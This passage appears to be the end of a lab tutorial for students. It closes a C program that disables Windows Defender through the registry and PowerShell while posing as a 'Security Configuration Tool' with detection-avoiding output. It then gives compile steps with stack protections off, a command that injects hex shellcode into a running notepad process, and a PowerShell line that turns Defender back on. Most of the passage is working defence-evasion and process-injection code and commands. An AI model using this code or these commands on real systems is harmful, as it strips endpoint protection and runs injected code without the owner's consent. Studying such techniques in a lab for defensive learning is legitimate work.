        ExecuteStealthCommand(commands[i]);
        Sleep(100);  // Small delay between commands
    }

    printf("[+] Commands executed\n");
    return TRUE;
}

int main(int argc, char* argv[]) {
    // Minimal output to avoid detection
    if (!IsElevated()) {
        printf("[-] Administrator privileges required\n");
        return 1;
    }

    printf("[*] Security Configuration Tool\n");
    printf("[*] Modifying system settings...\n\n");

    // Use both methods
    DisableViaRegistry();
    Sleep(500);
    DisableViaPowerShell();

    printf("\n[+] Configuration complete\n");
    printf("[*] Settings will take effect immediately\n");

    return 0;
}
```

**Compile and Use:**

```bash
# compile disable thingy
cl /O2 /GS- src\defender_stealth.c /Fe:bin\defender_stealth.exe advapi32.lib

# Compile the payload
csc /target:exe /out:payload.exe src\ExecuteAssemblyPayload.cs

# Usage examples
Get-Process notepad | Select-Object -ExpandProperty Id # find notepad id(open it first)
# try the next line with and without disabling defender, see what happens
# from an elevated terminal run .\bin\defender_stealth.exe
.\payload.exe inject 9348 505152535657556a605a6863616c6354594883ec2865488b32488b7618488b761048ad488b30488b7e3003573c8b5c17288b741f204801fe8b541f240fb72c178d5202ad813c0757696e4575ef8b741f1c4801fe8b34ae4801f799ffd74883c4305d5f5e5b5a5958c3 # inject shellcode
```

**Re-enable Defender (when done testing):**

```powershell
Set-MpPreference -DisableRealtimeMonitoring $false; Set-MpPreference -DisableBehaviorMonitoring $false; Set-MpPreference -DisableIOAVProtection $false; Set-MpPreference -DisableScriptScanning $false; Set-MpPreference -MAPSReporting 2; Set-MpPreference -SubmitSamplesConsent 1; Remove-MpPreference -ExclusionPath "C:\Windows_Mitigations_Lab" -ErrorAction SilentlyContinue; Remove-MpPreference -ExclusionProcess "payload.exe" -ErrorAction SilentlyContinue; Start-Service WinDefend; Write-Host "[+] Defender re-enabled" -ForegroundColor Green
```

### ETC

Dear student go find/write some other methods as well
